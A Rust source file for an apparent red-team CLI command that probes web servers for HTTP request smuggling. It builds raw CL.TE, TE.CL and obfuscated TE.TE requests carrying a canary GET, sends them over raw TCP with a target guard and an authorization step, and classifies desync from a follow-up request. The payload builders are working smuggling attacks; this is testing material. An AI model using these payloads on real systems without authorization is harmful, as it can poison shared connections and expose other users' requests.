//! `krafter red-team smuggle` — HTTP request smuggling probe via raw TCP.
//! Sends conflicting Content-Length / Transfer-Encoding requests to poison
//! the connection queue, then checks if a follow-up request is corrupted.

use crate::config::Ctx;
use crate::http::guard_target;
use crate::util;

mod raw;
mod report;
mod response;

const SETTLE_MS: u64 = 100;

pub async fn run(args: Args, ctx: &Ctx) -> anyhow::Result<()> {
    guard_target(&args.url, ctx.allow_remote, &ctx.allow_hosts)?;
    let (host, port, path) = parse_target(&args.url)?;
    let host_hdr = args.host_header.as_deref().unwrap_or(&host);
    let extra = util::parse_headers(&args.headers);
    let techniques = all_techniques(host_hdr, &path, &args.method, &args.canary_path, &extra);
    let preview = techniques
        .iter()
        .map(|t| format!("raw TCP {} to {host}:{port}", t.name))
        .collect::<Vec<_>>();
    if ctx.authorize_mutation("smuggle", &preview)? {
        return Ok(());
    }
    // Follow-up control request; its body is scanned for the smuggled canary.
    // Separate sockets cannot carry a poisoned queue, so the only sound signal is
    // the canary surfacing here — a bare status flip is benign flakiness, not desync.
    let control = format!("GET / HTTP/1.1\r\nHost: {host_hdr}\r\nConnection: close\r\n\r\n");
    if args.pipeline {
        let mut findings = Vec::new();
        for t in techniques {
            let probe = Probe::build(t);
            eprintln!("krafter: smuggle: pipelining {}", probe.technique.name);
            let outcome = raw::pipeline(
                &host,
                port,
                &probe.raw_request,
                control.as_bytes(),
                SETTLE_MS,
                &args.canary_path,
                args.smuggle_timeout_ms,
            )
            .await;
            findings.push(report::classify_pipeline(
                &outcome,
                &probe.technique,
                &args.canary_path,
            ));
        }
        report::emit(&args, &args.url, &findings);
        return Ok(());
    }
    let mut findings = Vec::new();
    for t in techniques {
        let probe = Probe::build(t);
        eprintln!(
            "krafter: smuggle: testing {} ({} bytes)",
            probe.technique.name,
            probe.raw_request.len()
        );
        let smuggle =
            raw::raw_request(&host, port, &probe.raw_request, args.smuggle_timeout_ms).await;
        tokio::time::sleep(tokio::time::Duration::from_millis(SETTLE_MS)).await;
        let followup =
            raw::raw_request(&host, port, control.as_bytes(), args.followup_timeout_ms).await;
        findings.push(report::classify(
            &smuggle,
            &followup,
            &probe.technique,
            &args.canary_path,
        ));
    }
    report::emit(&args, &args.url, &findings);
    Ok(())
}

fn parse_target(url: &str) -> anyhow::Result<(String, u16, String)> {
    let parsed = url::Url::parse(url).map_err(|e| anyhow::anyhow!("bad url: {e}"))?;
    let host = parsed.host_str().unwrap_or("127.0.0.1").to_string();
    let port = parsed.port().unwrap_or(80);
    let path = parsed.path().to_string();
    Ok((host, port, path))
}

const DEFAULT_METHOD: &str = "POST";
const DEFAULT_CANARY: &str = "/smuggled-canary-rtk";
const SMUGGLE_TIMEOUT_MS: u64 = 3000;
const FOLLOWUP_TIMEOUT_MS: u64 = 5000;

#[derive(clap::Args)]
pub struct Args {
    #[arg(long)]
    pub url: String,
    #[arg(long, default_value = DEFAULT_METHOD)]
    pub method: String,
    #[arg(long)]
    pub host_header: Option<String>,
    #[arg(long = "header", value_name = "K: V")]
    pub headers: Vec<String>,
    #[arg(long, default_value = DEFAULT_CANARY)]
    pub canary_path: String,
    #[arg(long, default_value_t = SMUGGLE_TIMEOUT_MS)]
    pub smuggle_timeout_ms: u64,
    #[arg(long, default_value_t = FOLLOWUP_TIMEOUT_MS)]
    pub followup_timeout_ms: u64,
    /// Send the payload and the follow-up on one connection, so a poisoned queue
    /// is visible instead of only the vector being flagged.
    #[arg(long)]
    pub pipeline: bool,
}

struct Technique {
    pub name: &'static str,
    pub request_line: String,
    pub header_lines: Vec<String>,
    pub body: Vec<u8>,
}

const CRLF: &str = "\r\n";

struct Probe {
    pub technique: Technique,
    pub raw_request: Vec<u8>,
}

fn all_techniques(
    host: &str,
    path: &str,
    method: &str,
    canary: &str,
    extra: &[(String, String)],
) -> Vec<Technique> {
    vec![
        cl_te(host, path, method, canary, extra),
        te_cl(host, path, method, canary, extra),
        te_te_obfuscated(host, path, method, canary, extra),
    ]
}

impl Probe {
    pub fn build(technique: Technique) -> Self {
        let raw = build_raw(&technique);
        Self {
            technique,
            raw_request: raw,
        }
    }
}

fn build_raw(t: &Technique) -> Vec<u8> {
    let mut r = Vec::new();
    r.extend_from_slice(t.request_line.as_bytes());
    r.extend_from_slice(CRLF.as_bytes());
    for line in &t.header_lines {
        r.extend_from_slice(line.as_bytes());
        r.extend_from_slice(CRLF.as_bytes());
    }
    r.extend_from_slice(CRLF.as_bytes());
    r.extend_from_slice(&t.body);
    r
}

const CHUNKED: &str = "chunked";

struct RequestHead {
    request_line: String,
    lines: Vec<String>,
}

fn base_headers(host: &str, path: &str, method: &str, extra: &[(String, String)]) -> RequestHead {
    let request_line = format!("{method} {path} HTTP/1.1");
    let mut lines = vec![format!("Host: {host}")];
    for (k, v) in extra {
        lines.push(format!("{k}: {v}"));
    }
    RequestHead {
        request_line,
        lines,
    }
}

fn smuggled_prefix(host: &str, canary: &str) -> String {
    format!("GET {canary} HTTP/1.1{CRLF}Host: {host}{CRLF}{CRLF}")
}

fn cl_te(
    host: &str,
    path: &str,
    method: &str,
    canary: &str,
    extra: &[(String, String)],
) -> Technique {
    let smuggled = smuggled_prefix(host, canary);
    let chunked_body = format!("0{CRLF}{CRLF}{smuggled}");
    let head = base_headers(host, path, method, extra);
    let cl = chunked_body.len().to_string();
    let mut lines = head.lines;
    lines.push(format!("Content-Length: {cl}"));
    lines.push(format!("Transfer-Encoding: {CHUNKED}"));
    Technique {
        name: "CL.TE",
        request_line: head.request_line,
        header_lines: lines,
        body: chunked_body.into_bytes(),
    }
}

fn te_cl(
    host: &str,
    path: &str,
    method: &str,
    canary: &str,
    extra: &[(String, String)],
) -> Technique {
    let smuggled = smuggled_prefix(host, canary);
    let chunked = format!("0{CRLF}{CRLF}");
    let chunked_len = chunked.len();
    let body = format!("{chunked}{smuggled}");
    let head = base_headers(host, path, method, extra);
    let mut lines = head.lines;
    lines.push(format!("Transfer-Encoding: {CHUNKED}"));
    lines.push(format!("Content-Length: {chunked_len}"));
    Technique {
        name: "TE.CL",
        request_line: head.request_line,
        header_lines: lines,
        body: body.into_bytes(),
    }
}

fn te_te_obfuscated(
    host: &str,
    path: &str,
    method: &str,
    canary: &str,
    extra: &[(String, String)],
) -> Technique {
    let smuggled = smuggled_prefix(host, canary);
    let chunked_body = format!("0{CRLF}{CRLF}{smuggled}");
    let head = base_headers(host, path, method, extra);
    let cl = chunked_body.len().to_string();
    let mut lines = head.lines;
    lines.push(format!("Content-Length: {cl}"));
    lines.push("Transfer-Encoding: chunked".to_string());
    lines.push("Transfer-Encoding: x".to_string());
    Technique {
        name: "TE.TE",
        request_line: head.request_line,
        header_lines: lines,
        body: chunked_body.into_bytes(),
    }
}

#[cfg(test)]
mod tests;
